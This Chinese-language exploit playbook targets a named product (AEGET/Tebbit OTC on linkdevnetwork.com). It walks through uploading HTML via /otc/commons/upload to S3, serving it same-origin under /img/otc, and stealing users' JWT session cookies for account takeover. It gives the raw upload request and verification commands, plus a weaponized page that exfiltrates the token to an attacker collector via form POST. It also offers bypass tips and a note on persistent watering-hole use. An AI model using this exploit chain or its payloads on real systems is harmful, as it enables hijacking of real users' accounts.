# AEGET/Tebbit OTC：/otc/commons/upload 零内容校验 → S3 → /img/otc 同源 text/html 直出 → 存储型 XSS → 域级 token 窃取

关联条目（同一产品、不同入口，先读这两条再动手）：
- `aeget-uc-u-file-upload-s3-content-type-html`（id 495）——/uc 入口的 S3 写入原语与「扩展名决定 MIME」结论
- `aeget-uc-file-upload-img-onerror-img-user-sameorigin-xss-tok`（id 496）——/uc + /img/user 的完整 XSS→接管链、Cookie 域取证方法、payload 矩阵

差异一句话：**/uc 面有 script 关键字黑名单；/otc 面连黑名单都没有**，只要 filename 末段是 `.html` 就落地并 text/html 直出。若目标上 /uc 已被加固或 /img/user 未直通，改打这条。

## 0. 结论速览

| 环节 | 结论 |
|---|---|
| 入口 | `POST https://<target>/otc/commons/upload`，multipart 字段名**固定 `file`**（`multipartFile`/`image` → 400） |
| 前置 | 任意一个有效 JWT（注册/登录链可自建账号） |
| 落地 | `https://<bucket>.s3.<region>.amazonaws.com/otc/<时间戳+序号>.<ext>`，ext 取 filename 最后一段 |
| 内容校验 | 无。按文件名决定落点与 Content-Type，不校验正文 |
| 桶权限 | 匿名 GET 200，`Content-Type: text/html`，`Server: AmazonS3`；列举 `?list-type=2` → 403 AccessDenied |
| 同源输出 | `GET https://<target>/img/otc/<同键>` → 200 `content-type: text/html`，body 与上传逐字节一致 |
| 会话位置 | 前端 `setSharedCookie` 写 `token` 到 `document.cookie`，`domain=.linkdevnetwork.com; path=/; secure; SameSite=None`，**非 HttpOnly**（Playwright 取证见 id 496 §6） |
| 影响 | 登录用户访问该 URL → 攻击者 JS 在目标源执行 → 读走完整 JWT → 该 apex 下任意子域账号接管 |
| 影响面 | 需部署开放 `/otc` 前缀与 `/img/otc/` 直通（本条在 dev 部署验证；生产未验证） |

## 1. 前置条件

1. 一个有效会话 JWT（本例来自自建手机号账号，token 由 `/uc/p/login/second` 返回）。
2. 公共头：`platform: web`、`version: 1.0.0`、`lang: en`、`tenantId: <租户，dev 为 3>`、`asi-uuid: <uuid4>`、`Authorization: <JWT 原值，不加 Bearer>`；带 `sign` 时用前端公钥对毫秒时间戳做 RSA_PKCS1v15 后 base64。
3. 受害者已在目标 apex 下任一子域登录（token Cookie 已落盘）。
4. 一个单向收集端（表单 POST / `Image().src` / `sendBeacon`），不需要 CORS 响应。

## 2. 上传（原始请求）

```http
POST /otc/commons/upload HTTP/1.1
Host: <target>
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 3
asi-uuid: <uuid4>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="probe.html"
Content-Type: image/png

\x89PNG\r\n\x1a\n<html><body><img src=x onerror="document.title=document.domain"></body></html>
--X--
```

响应：

```json
{"code":0,"msg":"success","data":"https://<bucket>.s3.<region>.amazonaws.com/otc/2026110118575450842000005.html"}
```

要点：
- 字段名只能是 `file`；改成 `multipartFile` / `image` 直接 `400 Bad Request`。
- 声明 `Content-Type: image/png` 不影响结果，正文不被解码校验；PNG 魔数前缀的作用只是「万一某层加校验时的免改版前缀」，实测该入口不带也能落 `.html`（不同部署先跑一次对照）。
- 名字里不要出现字面量 `script` 是 /uc 面的约束；/otc 面实测无此限制，但沿用 `<img onerror>` 更稳。

## 3. 两条回读都要验（判据）

```bash
# ① 匿名读 S3 原件：证明桶策略允许匿名、MIME 是 text/html
curl -s -o body.bin -w '%{http_code} %{content_type} %{size_download}\n' \
  'https://<bucket>.s3.<region>.amazonaws.com/otc/<键>.html'
xxd -l 16 body.bin      # 89 50 4e 47 0d 0a 1a 0a + 我们的 HTML

# ② 走应用同源代理：只有这条能在目标源下执行 JS
curl -sI 'https://<target>/img/otc/<键>.html'
# 期望 HTTP/2 200 / content-type: text/html / 无 CSP / 无 X-Content-Type-Options
curl -s  'https://<target>/img/otc/<键>.html' > viaproxy.bin
cmp body.bin viaproxy.bin && echo SAME

# ③ 真实浏览器执行（仅看响应头不算）
chromium --headless --disable-features=LocalNetworkAccessChecks \
  --dump-dom 'https://<target>/img/otc/<键>.html' | grep -oE '<title>[^<]*</title>'
# 期望：<title>aeget.linkdevnetwork.com</title>
```

四件套缺一不算：上传 `code==0` → 匿名 S3 200+text/html → `/img/otc` 200+text/html 同字节 → 浏览器引擎里脚本真的改了 DOM/title。

## 4. 武器页与窃取

```html
<!-- 前置 PNG 魔数由文件头提供；页面本体： -->
<!doctype html><html><body>
<img src="/nope.png" onerror="
var t=(document.cookie.match(/(?:^|; )token=([^;]+)/)||[])[1]||'';
fetch('/uc/u/user/infos',{headers:{'Authorization':t}}).then(r=>r.text()).then(x=>{
  var f=document.createElement('form');f.method='POST';f.action='http://<collector>/collect';f.target='cf';
  var i=document.createElement('input');i.type='hidden';i.name='d';
  i.value='DOMAIN='+document.domain+'|TOKEN='+t+'|INFO='+x;
  f.appendChild(i);document.body.appendChild(f);f.submit();
})">
</body></html>
```

为什么用表单 POST：带 `Authorization` 的跨域 fetch 触发预检且无 ACAO 读不到响应；表单 POST 是 simple request，单向发出即达。

回放验证（证明不是自己写的 Cookie）：

```http
GET /uc/u/user/infos HTTP/1.1
Host: <target>
Authorization: <从 document.cookie 读到的 token>
```

`200 {"code":0,"data":{"id":"...","tel":"..."}}` = 会话有效，接管成立。Cookie 域范围必须单独取证（Playwright 在 3 个子域打印 `document.cookie` + 一个 host-only 对照），方法见 id 496 §6。

## 5. 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| `400 Bad Request` | multipart 字段名不是 `file` | 固定 `name="file"` |
| `401` / 业务错误码 | 缺 platform/version/lang/tenantId/asi-uuid，或 Authorization 多了 `Bearer` | 补齐头，JWT 原值 |
| 返回 S3 直链但打开「什么都没发生」 | 用了 S3 域，跨源读不到 apex 的 Cookie | 必须用 `/img/otc/<键>` |
| `/img/otc/...` 回 SPA index / `application/octet-stream` | 该部署没配 `/img/otc` 直通，或代理按元数据下发 | 换 `.svg`（`image/svg+xml` 同样可执行）或双扩展 `a.jpg.html`；仍不行则放弃该部署 |
| 上传成功但落点名不带我的扩展名 | filename 无扩展名或被规范化 | 用 `<名>.html` / `<名>.jpg.html` |
| 桶列举 `?list-type=2` 403 | 正常，只按键读 | 不要指望列举，靠上传响应里的 data |
| 收不到外带 | 浏览器 LocalNetworkAccessChecks 拦回环；或用了跨域 fetch | `--disable-features=LocalNetworkAccessChecks` 或公网收集端；外带改表单 POST/Image |

## 6. 边界与负面知识

- 该入口**没有 /uc 面的 script 黑名单**：不要在 /otc 上浪费时间做 payload 变形矩阵，直接 `<img onerror>` 即可。
- 桶不可列举（403 AccessDenied），只能通过上传响应的 `data` 拿键；键形如 `<yyyymmddhhmmss><序号>`，不可预测。
- 对象长期有效（无 TTL 观测），等于持久水坑；清理需删对象或改桶策略。
- 生产 aeget.com 的 `/img/user/*` 已观测回落 SPA index（见 id 496）；`/img/otc/*` 在生产是否直通**未验证**，打到生产先只跑第 3 步的第 ② 条再谈影响。
- 上一条「同名 Cookie 域」的放大效应是双向的：任一子域旧 XSS 都能反打主站；但必须先实测 apex 共享，别按代码猜。